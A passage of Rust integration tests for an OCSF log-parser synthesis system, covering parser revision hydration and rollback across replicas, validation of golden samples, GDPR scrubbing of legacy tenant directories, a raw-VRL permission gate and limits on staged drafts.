                    draining: Arc::new(std::sync::atomic::AtomicBool::new(false)),
                    auto_parsers_dir: Some(root_dir.join("auto_parsers")),
                },
            );
            (syncer, reg, hydrated)
        };

        // Step A: Seed valid rev 1 in PG (`forged_parsers` + `forged_parser_revisions`), hydrate Warm Pod.
        sqlx::query("DELETE FROM forged_parser_revisions WHERE tenant_id = $1")
            .bind(tenant)
            .execute(&pool)
            .await
            .unwrap();
        sqlx::query("DELETE FROM forged_parsers WHERE tenant_id = $1")
            .bind(tenant)
            .execute(&pool)
            .await
            .unwrap();
        sqlx::query(
            "INSERT INTO forged_parsers \
             (tenant_id, name, canonical_name, source_hint, fingerprint, fingerprints, \
              yaml_body, status, current_revision, is_builtin_override, created_at, updated_at) \
             VALUES ($1, $2, $2, 'p101_lkg_feed', $3, jsonb_build_array($3), $4, 'active', 1, false, NOW(), NOW())",
        )
        .bind(tenant)
        .bind(&parser_name)
        .bind(&fp)
        .bind(&art_v1.parser_yaml)
        .execute(&pool)
        .await
        .unwrap();
        sqlx::query(
            "INSERT INTO forged_parser_revisions \
             (tenant_id, parser_name, revision, yaml_body, fingerprints, change_reason, created_at) \
             VALUES ($1, $2, 1, $3, jsonb_build_array($4), 'v1_seed', NOW())",
        )
        .bind(tenant)
        .bind(&parser_name)
        .bind(&art_v1.parser_yaml)
        .bind(&fp)
        .execute(&pool)
        .await
        .unwrap();

        let warm_tmp = tempfile::tempdir().unwrap();
        let (mut warm_syncer, warm_reg, _warm_hydrated) =
            make_syncer("warm-pod", warm_tmp.path());
        warm_syncer
            .hydrate_once()
            .await
            .expect("warm pod initial hydration must succeed");
        assert_ne!(
            warm_reg.parse_raw_for_tenant(tenant, Some("p101_lkg_feed"), sample, 1_780_000_000_000, 1).class_uid,
            0
        );

        // Step B: Promote BROKEN rev 2 (scalar `match_values`) in PG!
        sqlx::query(
            "INSERT INTO forged_parser_revisions \
             (tenant_id, parser_name, revision, yaml_body, fingerprints, change_reason, created_at) \
             VALUES ($1, $2, 2, $3, jsonb_build_array($4), 'broken_v2', NOW())",
        )
        .bind(tenant)
        .bind(&parser_name)
        .bind(&broken_scalar_yaml)
        .bind(&fp)
        .execute(&pool)
        .await
        .unwrap();
        sqlx::query(
            "UPDATE forged_parsers SET current_revision = 2, yaml_body = $3, updated_at = NOW() \
             WHERE tenant_id = $1 AND name = $2",
        )
        .bind(tenant)
        .bind(&parser_name)
        .bind(&broken_scalar_yaml)
        .execute(&pool)
        .await
        .unwrap();

        // Warm pod syncs rev 2 -> MUST NOT return Err AND MUST stay on valid LKG rev 1!
        warm_syncer
            .hydrate_once()
            .await
            .expect("P1-01: broken rev 2 must NOT return retryable Err on warm pod");

        // Brand-new Fresh pod starts cold against broken rev 2 -> MUST NOT wedge `/readyz`
        // AND MUST deterministically converge to the EXACT SAME LKG rev 1 as the warm pod!
        let fresh_tmp = tempfile::tempdir().unwrap();
        let (mut fresh_syncer, fresh_reg, _fresh_hydrated) =
            make_syncer("fresh-pod", fresh_tmp.path());
        fresh_syncer
            .hydrate_once()
            .await
            .expect("P1-01: broken rev 2 must NOT wedge /readyz on fresh pod");
        let warm_rec = warm_reg.parse_raw_for_tenant(tenant, Some("p101_lkg_feed"), sample, 1_780_000_000_001, 2);
        let fresh_rec = fresh_reg.parse_raw_for_tenant(tenant, Some("p101_lkg_feed"), sample, 1_780_000_000_001, 2);
        assert_ne!(warm_rec.class_uid, 0, "warm pod keeps LKG rev 1 live");
        assert_eq!(
            fresh_rec.class_uid, warm_rec.class_uid,
            "P1-01: fresh pod must converge to the exact same LKG rev 1 as warm pod!"
        );

        // Step C: Now delete rev 1 from history so NO valid LKG revision exists -> BOTH warm and
        // fresh pods must unload cleanly (class_uid == 0) AND return Ok (zero divergence)!
        sqlx::query(
            "DELETE FROM forged_parser_revisions WHERE tenant_id = $1 AND parser_name = $2 AND revision = 1",
        )
        .bind(tenant)
        .bind(&parser_name)
        .execute(&pool)
        .await
        .unwrap();
        sqlx::query(
            "UPDATE forged_parsers SET current_revision = 3, yaml_body = $3, updated_at = NOW() \
             WHERE tenant_id = $1 AND name = $2",
        )
        .bind(tenant)
        .bind(&parser_name)
        .bind(&broken_scalar_yaml)
        .execute(&pool)
        .await
        .unwrap();

        warm_syncer.hydrate_once().await.expect("warm pod rev 3 no-LKG must succeed");
        fresh_syncer.hydrate_once().await.expect("fresh pod rev 3 no-LKG must succeed");
        assert_eq!(
            warm_reg.parse_raw_for_tenant(tenant, Some("p101_lkg_feed"), sample, 1_780_000_000_002, 3).class_uid,
            0,
            "P1-01: warm pod must unload stale copy when no valid LKG exists so warm == fresh"
        );
        assert_eq!(
            fresh_reg.parse_raw_for_tenant(tenant, Some("p101_lkg_feed"), sample, 1_780_000_000_002, 3).class_uid,
            0,
            "P1-01: fresh pod must also have no active parser when no valid LKG exists"
        );
    }

    #[test]
    fn astra_r3_p1_01_whitespace_only_golden_rejected_terminally() {
        let ws_yaml = r#"
name: ws_golden_ocsf
match_values: ["ws_golden"]
ocsf_version: "1.10.0"
samples:
  - raw: "   \t\n  "
    expect:
      class_uid: 4001
parser_vrl: |
  . = { "class_uid": 4001, "category_uid": 4, "activity_id": 1, "type_uid": 400101 }
"#;
        assert!(
            validate_cold_parser_yaml_schema(ws_yaml).is_err(),
            "P1-01: whitespace-only golden `raw` must fail strict cold schema validation"
        );
        assert!(
            validate_parser_yaml(ws_yaml, &[], None).is_err(),
            "P1-01: whitespace-only golden `raw` must fail validate_parser_yaml"
        );

        // A YAML with no embedded goldens returns deterministic terminal rejection `Ok(promoted=false)`,
        // NEVER retryable `Err` wedging `/readyz`!
        let no_golden_yaml = r#"
name: no_golden_ocsf
match_values: ["no_golden"]
ocsf_version: "1.10.0"
parser_vrl: |
  . = { "class_uid": 4001, "category_uid": 4, "activity_id": 1, "type_uid": 400101 }
"#;
        let reg = ParserRegistry::new();
        let bridge = ForgeAutoSynthesizer::offline();
        let res = bridge
            .promote_parser_yaml_with_replace_mode(
                &reg,
                no_golden_yaml,
                Some("tenant-p101"),
                None,
                &[],
                Some("no_golden"),
                &[],
                Some("pg_control_plane_sync"),
                None,
                false,
                false,
                true,
            )
            .expect("missing embedded goldens must return deterministic Ok(promoted=false), not Err");
        assert!(!res.promoted);
        assert!(
            res.rejection_reason
                .as_deref()
                .is_some_and(|r| r.contains("missing_embedded_goldens")),
            "expected missing_embedded_goldens rejection, got {:?}",
            res.rejection_reason
        );
    }

    #[tokio::test]
    async fn astra_r3_p1_09_warm_authoritative_rollback_drops_stale_f2_matching_cold() {
        let tenant = "tenant-r3-p109";
        let f1_samples = vec![
            r#"{"timestamp":"2026-12-01T00:00:01Z","src_ip":"10.0.0.1","dst_ip":"10.0.0.2","action":"allow","proto":"tcp"}"#.to_string(),
            r#"{"timestamp":"2026-12-01T00:00:02Z","src_ip":"10.0.0.3","dst_ip":"10.0.0.4","action":"deny","proto":"udp"}"#.to_string(),
        ];
        let f2_sample = r#"{"timestamp":"2026-12-01T00:00:05Z","src_ip":"10.0.0.5","dst_ip":"10.0.0.6","action":"allow","proto":"tcp","extra_v2_only_field":"shape2"}"#;
        let fp1 = structural_fingerprint(&f1_samples[0]);
        let fp2 = structural_fingerprint(f2_sample);
        assert_ne!(fp1, fp2);

        let engine = ForgeEngine::offline(ForgeConfig::default());
        let art_v1 = engine.forge(&f1_samples, Some("p109_fw")).await.unwrap();
        assert!(art_v1.verification.passed);
        let repair_v2 = engine
            .repair_on_drift(&art_v1.parser_yaml, &[f2_sample.to_string()])
            .await
            .unwrap();
        assert!(repair_v2.promotion_allowed);

        // Warm replica: install v1, then repair to v2 (binds BOTH F1 and F2).
        let warm_reg = ParserRegistry::new();
        let warm_bridge = ForgeAutoSynthesizer::offline();
        let r1 = warm_bridge
            .promote_parser_yaml_with_replace_mode(
                &warm_reg,
                &art_v1.parser_yaml,
                Some(tenant),
                Some(&fp1),
                &[fp1.clone()],
                Some("p109_fw"),
                &[],
                Some("promote"),
                None,
                false,
                true,
                false,
            )
            .unwrap();
        assert!(r1.promoted);
        let r2 = warm_bridge
            .promote_parser_yaml_with_replace_mode(
                &warm_reg,
                &repair_v2.artifact.parser_yaml,
                Some(tenant),
                Some(&fp1),
                &[fp1.clone(), fp2.clone()],
                Some("p109_fw"),
                &[f2_sample.to_string()],
                Some("repair"),
                None,
                false,
                true,
                false,
            )
            .unwrap();
        assert!(r2.promoted);
        assert_ne!(
            warm_reg.parse_raw_for_tenant(tenant, None, f2_sample, 1_780_000_000_000, 1).class_uid,
            0,
            "warm v2 must route F2 before rollback"
        );

        // Authoritative rollback back to v1 (`F1` only) with `is_repair = true` (builtin-override
        // shape) AND `replace_fingerprints = true`!
        let r_rb = warm_bridge
            .promote_parser_yaml_with_replace_mode(
                &warm_reg,
                &art_v1.parser_yaml,
                Some(tenant),
                Some(&fp1),
                &[fp1.clone()],
                Some("p109_fw"),
                &[],
                Some("pg_control_plane_sync"),
                None,
                false,
                true,
                true,
            )
            .unwrap();
        assert!(r_rb.promoted);

        // Cold replica starting directly at rolled-back v1 (`F1` only).
        let cold_reg = ParserRegistry::new();
        let cold_bridge = ForgeAutoSynthesizer::offline();
        let r_cold = cold_bridge
            .promote_parser_yaml_with_replace_mode(
                &cold_reg,
                &art_v1.parser_yaml,
                Some(tenant),
                Some(&fp1),
                &[fp1.clone()],
                Some("p109_fw"),
                &[],
                Some("pg_control_plane_sync"),
                None,
                false,
                true,
                true,
            )
            .unwrap();
        assert!(r_cold.promoted);

        // Warm and cold MUST agree on BOTH F1 (routed) and F2 (dropped -> class_uid 0)!
        let warm_f1 = warm_reg.parse_raw_for_tenant(tenant, None, &f1_samples[0], 1_780_000_000_001, 2);
        let cold_f1 = cold_reg.parse_raw_for_tenant(tenant, None, &f1_samples[0], 1_780_000_000_001, 2);
        assert_ne!(warm_f1.class_uid, 0);
        assert_eq!(warm_f1.class_uid, cold_f1.class_uid);

        let warm_f2 = warm_reg.parse_raw_for_tenant(tenant, None, f2_sample, 1_780_000_000_002, 3);
        let cold_f2 = cold_reg.parse_raw_for_tenant(tenant, None, f2_sample, 1_780_000_000_002, 3);
        assert_eq!(
            warm_f2.class_uid, 0,
            "P1-09: warm authoritative rollback MUST drop stale F2 binding instead of unioning it"
        );
        assert_eq!(
            warm_f2.class_uid, cold_f2.class_uid,
            "warm and cold replicas must converge identically on F2 after rollback"
        );
    }

    #[tokio::test]
    async fn astra_r3_p1_10_daemon_staged_feed_a_does_not_suppress_feed_b() {
        let reg = ParserRegistry::new();
        let tenant = "tenant-r3-p110";
        let sample_a = r#"{"timestamp":"2026-12-01T01:00:01Z","src_ip":"10.1.1.1","dst_ip":"10.1.1.2","action":"allow","msg":"alpha"}"#;
        let sample_b = r#"{"timestamp":"2026-12-01T01:00:02Z","src_ip":"10.2.2.1","dst_ip":"10.2.2.2","action":"deny","msg":"beta"}"#;
        let fp = structural_fingerprint(sample_a);
        assert_eq!(fp, structural_fingerprint(sample_b), "same JSON keyset -> same fingerprint");

        // Record 3 quarantined samples for feed_a and 3 for feed_b in the SAME tenant with SAME fingerprint.
        for i in 0..3 {
            reg.quarantine().record_scoped_with_fingerprint_and_hint(
                tenant,
                0,
                Some("feed_alpha"),
                &fp,
                sample_a,
                1_780_000_000_000 + i,
            );
            reg.quarantine().record_scoped_with_fingerprint_and_hint(
                tenant,
                0,
                Some("feed_beta"),
                &fp,
                sample_b,
                1_780_000_000_100 + i,
            );
        }

        let dir = tempfile::tempdir().unwrap();
        let bridge = Arc::new(ForgeAutoSynthesizer::offline());
        let daemon = ForgeDaemon::new(
            ForgeDaemonConfig {
                enabled: true,
                auto_promote: false,
                min_samples: 3,
                ..ForgeDaemonConfig::default()
            },
            bridge,
        );

        let rep1 = daemon.run_once(&reg, Some(dir.path())).await;
        assert_eq!(
            rep1.staged_count, 2,
            "P1-10: staging feed_alpha MUST NOT suppress feed_beta sharing (tenant, fingerprint): {rep1:?}"
        );
        assert_eq!(rep1.buckets_skipped_backoff, 0, "{rep1:?}");
        let drafts = daemon.list_staged_drafts(Some(tenant));
        assert_eq!(drafts.len(), 2, "both feeds must retain distinct staged drafts");
        assert!(drafts.iter().any(|d| d.source_hint.as_deref() == Some("feed_alpha")));
        assert!(drafts.iter().any(|d| d.source_hint.as_deref() == Some("feed_beta")));

        // Second cycle skips already-staged feed_alpha & feed_beta, while a brand-new feed_gamma
        // sharing the EXACT same `(tenant, fingerprint)` is STILL processed and staged!
        let sample_c = r#"{"timestamp":"2026-12-01T01:00:03Z","src_ip":"10.3.3.1","dst_ip":"10.3.3.2","action":"drop","msg":"gamma"}"#;
        for i in 0..3 {
            reg.quarantine().record_scoped_with_fingerprint_and_hint(
                tenant,
                0,
                Some("feed_gamma"),
                &fp,
                sample_c,
                1_780_000_000_200 + i,
            );
        }
        let rep2 = daemon.run_once(&reg, Some(dir.path())).await;
        assert_eq!(rep2.buckets_skipped_backoff, 2, "only previously staged feeds skipped: {rep2:?}");
        assert_eq!(rep2.staged_count, 1, "feed_gamma must NOT be suppressed by staged feed_alpha/feed_beta: {rep2:?}");
        assert_eq!(daemon.list_staged_drafts(Some(tenant)).len(), 3);
    }

    #[test]
    fn rc3_ws3_gdpr_scrub_covers_legacy_mixed_case_acme_hashed_dir_and_memory_scrubber() {
        use crate::storage::live_store::{GdprErasureMode, GdprErasureRule, GdprMemoryScrubber};

        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();

        // Pre-upgrade legacy directory name produced by `sanitize_tenant_dir("Acme")` -> `acme_<8hex>`.
        let legacy_acme_dir = sanitize_tenant_dir("Acme").unwrap();
        assert_ne!(legacy_acme_dir, "acme", "legacy mixed-case Acme hashed dir must differ from canonical 'acme'");
        let globex_dir = sanitize_tenant_dir("globex").unwrap();

        let pii = "victim@acme.test";
        let yaml_with_pii = format!(
            "name: acme_vpn_ocsf\nmatch_values:\n  - acme_vpn\nsamples:\n  - 'user={pii} action=login'\nvrl: |\n  .class_uid = 3002\n"
        );
        let meta_acme = serde_json::json!({
            "tenant_id": "Acme",
            "parser_name": "acme_vpn_ocsf",
            "last_drift_blocked_reason": format!("drift sample {pii}")
        });
        let meta_globex = serde_json::json!({
            "tenant_id": "globex",
            "parser_name": "globex_vpn_ocsf",
            "last_drift_blocked_reason": format!("other tenant {pii}")
        });

        // Write active, staged, revision, and .drift_blocked.json artifacts under legacy `acme_<8hex>` + `"Acme"`.
        let active_acme = root.join(&legacy_acme_dir).join("acme_vpn_ocsf");
        let staged_acme = root.join(STAGED_SUBDIR).join(&legacy_acme_dir).join("acme_vpn_ocsf");
        let rev_acme = root.join(REVISIONS_SUBDIR).join(&legacy_acme_dir).join("acme_vpn_ocsf");
        let active_globex = root.join(&globex_dir).join("globex_vpn_ocsf");
        for d in [&active_acme, &staged_acme, &rev_acme, &active_globex] {
            std::fs::create_dir_all(d).unwrap();
        }
        std::fs::write(active_acme.join(PARSER_YAML_FILENAME), &yaml_with_pii).unwrap();
        std::fs::write(active_acme.join(FORGE_META_FILENAME), serde_json::to_vec(&meta_acme).unwrap()).unwrap();
        std::fs::write(staged_acme.join(PARSER_YAML_FILENAME), &yaml_with_pii).unwrap();
        std::fs::write(staged_acme.join(FORGE_META_FILENAME), serde_json::to_vec(&meta_acme).unwrap()).unwrap();
        std::fs::write(rev_acme.join("v1.yaml"), &yaml_with_pii).unwrap();
        std::fs::write(rev_acme.join("v1.meta.json"), serde_json::to_vec(&meta_acme).unwrap()).unwrap();
        std::fs::write(active_globex.join(PARSER_YAML_FILENAME), &yaml_with_pii).unwrap();
        std::fs::write(active_globex.join(FORGE_META_FILENAME), serde_json::to_vec(&meta_globex).unwrap()).unwrap();
        let drift_blocked = serde_json::json!([
            [["Acme", "acme_vpn_ocsf"], { "reason": format!("blocked on {pii}"), "regression_errors": [format!("err {pii}")] }],
            [["globex", "globex_vpn_ocsf"], { "reason": format!("globex {pii}"), "regression_errors": [] }]
        ]);
        std::fs::write(root.join(DRIFT_BLOCKED_FILENAME), serde_json::to_vec(&drift_blocked).unwrap()).unwrap();

        // 1. `GdprMemoryScrubber` built from normalized lowercase rule `"acme"` MUST scrub mixed-case `"Acme"`!
        let scrubber = GdprMemoryScrubber::new(&[GdprErasureRule {
            rule_id: "r1".into(),
            tenant_id: "acme".into(),
            subject_values: vec![pii.into()],
            subject_hashes: vec![],
            subject_lengths: vec![],
            created_at_ms: 0,
            mode: GdprErasureMode::DropMatchingRows,
            subject_hash_alg: None,
        }]);
        let mut sample = format!("raw sample for {pii}");
        assert!(scrubber.scrub_text("Acme", &mut sample), "GdprMemoryScrubber must match mixed-case 'Acme'");
        assert!(!sample.contains(pii));
        let mut other_sample = format!("raw sample for {pii}");
        assert!(!scrubber.scrub_text("globex", &mut other_sample), "GdprMemoryScrubber must isolate 'globex'");

        // 2. `scrub_auto_parsers_dir_for_gdpr` for normalized `"acme"` MUST scrub ALL legacy `acme_<8hex>` artifacts
        //    and `"Acme"` `.drift_blocked.json` entries without touching `"globex"`.
        let scrub_fn = |s: &mut String| scrubber.scrub_text("Acme", s);
        let scrubbed = scrub_auto_parsers_dir_for_gdpr(root, "acme", &scrub_fn).unwrap();
        assert!(scrubbed >= 4, "expected active+staged+rev+drift_blocked scrubbed, got {scrubbed}");

        for p in [
            active_acme.join(PARSER_YAML_FILENAME),
            active_acme.join(FORGE_META_FILENAME),
            staged_acme.join(PARSER_YAML_FILENAME),
            staged_acme.join(FORGE_META_FILENAME),
            rev_acme.join("v1.yaml"),
            rev_acme.join("v1.meta.json"),
        ] {
            let content = std::fs::read_to_string(&p).unwrap();
            assert!(!content.contains(pii), "residual PII left in {}", p.display());
        }
        let db_text = std::fs::read_to_string(root.join(DRIFT_BLOCKED_FILENAME)).unwrap();
        assert!(!db_text.contains("blocked on victim@acme.test"), "Acme .drift_blocked.json entry must be scrubbed");
        assert!(db_text.contains("globex victim@acme.test"), "globex .drift_blocked.json entry must remain untouched");
        assert!(
            std::fs::read_to_string(active_globex.join(FORGE_META_FILENAME))
                .unwrap()
                .contains(pii),
            "globex parser directory must remain untouched"
        );
    }

    #[test]
    fn rc3_ws3_legacy_mixed_case_parser_dirs_canonical_wins_revisions_visible_and_delete_prevents_resurrection() {
        let tmp = tempfile::tempdir().unwrap();
        let auto_dir = auto_parsers_dir_for_data_dir(tmp.path());
        let samples = unknown_http_samples();
        let fp = structural_fingerprint(&samples[0]);
        let ingest_ms = chrono::Utc::now().timestamp_millis();

        let parser_name = "acme_edge_ocsf";
        let yaml_v1 = versioned_http_parser_yaml(parser_name, "legacy-v1", &samples);
        let yaml_v2 = versioned_http_parser_yaml(parser_name, "canonical-v2", &samples);

        // Pre-upgrade legacy directory produced by `sanitize_tenant_dir("Acme")` -> `acme_<8hex>`.
        let legacy_acme_dir = sanitize_tenant_dir("Acme").unwrap();
        let canonical_acme_dir = sanitize_tenant_dir("acme").unwrap();
        assert_ne!(legacy_acme_dir, canonical_acme_dir);
        assert_eq!(canonical_acme_dir, "acme");

        let legacy_active = auto_dir.join(&legacy_acme_dir).join(parser_name);
        let legacy_rev = auto_dir
            .join(REVISIONS_SUBDIR)
            .join(&legacy_acme_dir)
            .join(parser_name);
        let canonical_active = auto_dir.join(&canonical_acme_dir).join(parser_name);
        for d in [&legacy_active, &legacy_rev, &canonical_active] {
            fs::create_dir_all(d).unwrap();
        }

        let legacy_meta = ForgePersistedMeta {
            parser_name: parser_name.to_string(),
            source_type: parser_name.to_string(),
            ocsf_version: "1.10.0".to_string(),
            tenant_id: "Acme".to_string(),
            fingerprints: vec![fp.clone()],
            backend_used: "legacy".to_string(),
            revision: 1,
            updated_at_ms: 1_700_000_000_000,
            baseline_unmapped_keys: Vec::new(),
            ir: None,
            is_builtin_override: false,
            disabled: false,
        };
        let legacy_rev_meta = ParserRevisionMeta {
            version: 1,
            parser_name: parser_name.to_string(),
            source_type: parser_name.to_string(),
            ocsf_version: "1.10.0".to_string(),
            tenant_id: "Acme".to_string(),
            fingerprints: vec![fp.clone()],
            backend_used: "legacy".to_string(),
            created_at_ms: 1_700_000_000_000,
            yaml_bytes: yaml_v1.len(),
            yaml_hash: yaml_content_hash(&yaml_v1),
            baseline_unmapped_keys: Vec::new(),
            ir: None,
            is_builtin_override: false,
            rollback_from_version: None,
        };
        let canonical_meta = ForgePersistedMeta {
            tenant_id: "acme".to_string(),
            backend_used: "canonical".to_string(),
            revision: 2,
            updated_at_ms: 1_700_000_100_000,
            ..legacy_meta.clone()
        };

        fs::write(legacy_active.join(PARSER_YAML_FILENAME), &yaml_v1).unwrap();
        fs::write(
            legacy_active.join(FORGE_META_FILENAME),
            serde_json::to_vec_pretty(&legacy_meta).unwrap(),
        )
        .unwrap();
        fs::write(legacy_rev.join("v1.yaml"), &yaml_v1).unwrap();
        fs::write(
            legacy_rev.join("v1.meta.json"),
            serde_json::to_vec_pretty(&legacy_rev_meta).unwrap(),
        )
        .unwrap();
        fs::write(canonical_active.join(PARSER_YAML_FILENAME), &yaml_v2).unwrap();
        fs::write(
            canonical_active.join(FORGE_META_FILENAME),
            serde_json::to_vec_pretty(&canonical_meta).unwrap(),
        )
        .unwrap();

        // 1. Restart reload MUST prefer canonical `acme/` (v2) over legacy `acme_<8hex>/` (v1),
        //    even though `acme` sorts lexicographically BEFORE `acme_<8hex>`.
        let reg = ParserRegistry::new();
        let bridge = ForgeAutoSynthesizer::offline();
        let load_rep = bridge
            .load_persisted_auto_parsers(&reg, &auto_dir)
            .expect("load persisted parsers");
        assert_eq!(load_rep.loaded_ok, 1, "{load_rep:?}");
        let parsed = reg.parse_raw_for_tenant("acme", None, &samples[0], ingest_ms, 0);
        assert_eq!(parsed.class_uid, 4002);
        assert_eq!(
            parsed.payload["metadata"]["product"]["version"],
            "canonical-v2",
            "canonical acme/ copy must win over stale legacy acme_<hash>/ copy"
        );

        // 2. `list_parser_revisions` for normalized `"acme"` MUST still surface legacy `v1` in
        //    `.revisions/acme_<8hex>/`.
        let revs = list_parser_revisions(&auto_dir, "acme", parser_name).unwrap();
        assert_eq!(revs.len(), 1, "expected legacy v1 revision to be visible: {revs:?}");
        assert_eq!(revs[0].version, 1);
        assert_eq!(revs[0].tenant_id, "acme");

        // 3. `rollback_parser` to legacy `v1` MUST succeed and archive the new rollback revision
        //    without colliding with legacy `v1` (new version >= 2).
        let rb = bridge
            .rollback_parser(&reg, &auto_dir, "acme", parser_name, 1)
            .expect("rollback to legacy v1 succeeds");
        assert!(
            rb.new_revision >= 2,
            "new archived revision must advance past legacy v1, got {}",
            rb.new_revision
        );
        let after_rb = reg.parse_raw_for_tenant("acme", None, &samples[0], ingest_ms, 0);
        assert_eq!(after_rb.payload["metadata"]["product"]["version"], "legacy-v1");

        // 4. `set_parser_disabled(..., true)` followed by restart MUST NOT resurrect the parser
        //    from the legacy active directory.
        bridge
            .set_parser_disabled(&reg, Some(&auto_dir), "acme", parser_name, true)
            .expect("disable parser");
        let reg_disabled = ParserRegistry::new();
        let bridge_disabled = ForgeAutoSynthesizer::offline();
        let disabled_rep = bridge_disabled
            .load_persisted_auto_parsers(&reg_disabled, &auto_dir)
            .unwrap();
        assert_eq!(disabled_rep.loaded_ok, 0, "disabled parser must not load: {disabled_rep:?}");
        assert_eq!(disabled_rep.disabled_skipped, 1);

        // 5. `delete_parser` MUST delete BOTH canonical `acme/` and legacy `acme_<8hex>/` so
        //    a subsequent restart finds 0 parsers (no resurrection).
        bridge_disabled
            .delete_parser(&reg_disabled, Some(&auto_dir), "acme", parser_name)
            .expect("delete parser");
        assert!(!canonical_active.exists(), "canonical active dir must be deleted");
        assert!(!legacy_active.exists(), "legacy active dir must be deleted");
        let reg_after_del = ParserRegistry::new();
        let bridge_after_del = ForgeAutoSynthesizer::offline();
        let del_rep = bridge_after_del
            .load_persisted_auto_parsers(&reg_after_del, &auto_dir)
            .unwrap();
        assert_eq!(del_rep.total_found, 0, "deleted parser must not resurrect: {del_rep:?}");
        assert_eq!(del_rep.loaded_ok, 0);
    }

    #[test]
    fn dry_run_cold_promote_and_replace_mode_honor_allow_raw_vrl_strictly() {
        ocsf_forge::vrl_sandbox::permit_in_process_for_test_harness();
        let samples = vec![
            r#"{"ts":"2026-07-15T12:00:00Z","src":"192.0.2.10","dst":"198.51.100.20","bytes":128}"#
                .to_string(),
            r#"{"ts":"2026-07-15T12:01:00Z","src":"192.0.2.11","dst":"198.51.100.21","bytes":256}"#
                .to_string(),
        ];
        // Hand-written raw VRL parser with NO `ir:` block
        let raw_vrl = r#"raw = string!(.message)
p, err = parse_json(raw)
if err != null || !is_object(p) {
    . = {
        "class_uid": 0,
        "class_name": "Base Event",
        "category_uid": 0,
        "category_name": "Uncategorized",
        "activity_id": 0,
        "activity_name": "Unknown",
        "type_uid": 0,
        "severity_id": 1,
        "severity": "Informational",
        "status_id": 0,
        "status": "Unknown",
        "time": to_unix_timestamp(now(), unit: "milliseconds"),
        "raw_data": raw,
        "metadata": {
            "version": "1.10.0",
            "uid": uuid_v4(),
            "log_source": "raw_net",
            "product": { "name": "RawNet", "vendor_name": "Acme" }
        }
    }
    return .
}
p = object!(p)
ts_str = string!(get!(p, ["ts"]))
t, _ = parse_timestamp(ts_str, "%+")
. = {
    "class_uid": 4001,
    "class_name": "Network Activity",
    "category_uid": 4,
    "category_name": "Network Activity",
    "activity_id": 1,
    "activity_name": "Open",
    "type_uid": 400101,
    "severity_id": 1,
    "severity": "Informational",
    "status_id": 1,
    "status": "Success",
    "time": to_unix_timestamp(t, unit: "milliseconds"),
    "raw_data": raw,
    "src_endpoint": { "ip": string!(get!(p, ["src"])) },
    "dst_endpoint": { "ip": string!(get!(p, ["dst"])) },
    "traffic": { "bytes": int!(get!(p, ["bytes"])) },
    "metadata": {
        "version": "1.10.0",
        "uid": uuid_v4(),
        "log_source": "raw_net",
        "product": { "name": "RawNet", "vendor_name": "Acme" }
    }
}
"#;
        let raw_yaml = format!(
            "name: raw_net_ocsf\ndisplay_name: RawNet\nversion: \"1.0.0\"\nocsf_version: \"1.10.0\"\nmatch_values:\n  - raw_net\nvendor: Acme\nproduct: RawNet\nparser_vrl: |\n{}\nsamples:\n  - raw: '{}'\n    expect:\n      class_uid: 4001\n      activity_id: 1\n  - raw: '{}'\n    expect:\n      class_uid: 4001\n      activity_id: 1\n",
            raw_vrl
                .lines()
                .map(|l| format!("  {l}"))
                .collect::<Vec<_>>()
                .join("\n"),
            samples[0],
            samples[1]
        );

        // 1. Default (`allow_raw_vrl = false`) MUST still fail-closed with RAW_VRL_REQUIRES_IR!
        let denied = dry_run_cold_promote_yaml(&raw_yaml, "default", None, &[], Some("raw_net"), false)
            .expect("dry_run returns deterministic rejection");
        assert!(!denied.promoted, "raw VRL without allow_raw_vrl must be rejected");
        assert!(
            denied.diagnostics.iter().any(|d| d.code == "RAW_VRL_REQUIRES_IR"),
            "expected RAW_VRL_REQUIRES_IR, got {:?}",
            denied.diagnostics
        );

        // 2. Explicit `allow_raw_vrl = true` passes cold precheck AND promotes cleanly!
        let allowed = dry_run_cold_promote_yaml_with_options(
            &raw_yaml,
            "default",
            None,
            &[],
            Some("raw_net"),
            false,
            true,
        )
        .expect("dry_run with allow_raw_vrl=true");
        assert!(
            allowed.promoted,
            "raw VRL with allow_raw_vrl=true should pass cold precheck, reason={:?}, diags={:?}",
            allowed.rejection_reason,
            allowed.diagnostics
        );

        // 3. Direct promote via `promote_parser_yaml_with_replace_mode_and_raw_vrl(..., true)`
        let reg = ParserRegistry::new();
        let bridge = ForgeAutoSynthesizer::offline();
        let live = bridge
            .promote_parser_yaml_with_replace_mode_and_raw_vrl(
                &reg,
                &raw_yaml,
                Some("default"),
                None,
                &[],
                Some("raw_net"),
                &[],
                Some("direct_promote"),
                None,
                false,
                false,
                true,
                true,
            )
            .expect("live raw VRL promote");
        assert!(live.promoted, "reason={:?}", live.rejection_reason);
        let parsed = reg.parse_raw_for_tenant("default", Some("raw_net"), &samples[0], 1_784_116_800_000, 0);
        assert_eq!(parsed.class_uid, 4001);
        assert_eq!(parsed.payload["src_endpoint"]["ip"], "192.0.2.10");
    }

    fn staged(tenant: &str, n: i64, bytes: usize) -> (StagedDraftKey, StagedParserDraft) {
        let name = format!("p{n}");
        (
            StagedDraftKey {
                tenant_id: tenant.to_string(),
                source_type_id: 0,
                normalized_source_hint: String::new(),
                fingerprint: format!("fp{n}"),
                parser_name_lc: name.clone(),
            },
            StagedParserDraft {
                parser_name: name,
                tenant_id: tenant.to_string(),
                fingerprint: format!("fp{n}"),
                source_type_id: 0,
                source_hint: None,
                source_type: "x".to_string(),
                ocsf_version: "1.10.0".to_string(),
                backend_used: "offline".to_string(),
                is_drift_repair: false,
                staged_at_ms: n,
                parser_yaml: "y".repeat(bytes),
                staged_path: None,
            },
        )
    }

    #[test]
    fn f264_staged_drafts_are_bounded_per_tenant_and_in_total() {
        let limits = StagedDraftLimits { tenant_drafts: 3, tenant_bytes: 100, total_drafts: 5, total_bytes: 160 };
        let mut st = ForgeDaemonState::default();
        let add = |st: &mut ForgeDaemonState, t: &str, n: i64, bytes: usize| -> Vec<String> {
            let (k, d) = staged(t, n, bytes);
            st.insert_staged_draft(k, d, limits).into_iter().map(|d| format!("{}/{}", d.tenant_id, d.parser_name)).collect()
        };
        assert!(add(&mut st, "quiet", 0, 10).is_empty());
        for n in 1..=3 {
            assert!(add(&mut st, "noisy", n, 10).is_empty());
        }
        // Count and byte limits drop the noisy tenant's own oldest drafts.
        assert_eq!(add(&mut st, "noisy", 4, 10), ["noisy/p1"]);
        assert_eq!(add(&mut st, "noisy", 5, 85), ["noisy/p2", "noisy/p3"]);
        // The total limit takes from the largest tenant, not from the oldest draft.
        assert_eq!(add(&mut st, "third", 6, 60), ["noisy/p4"]);
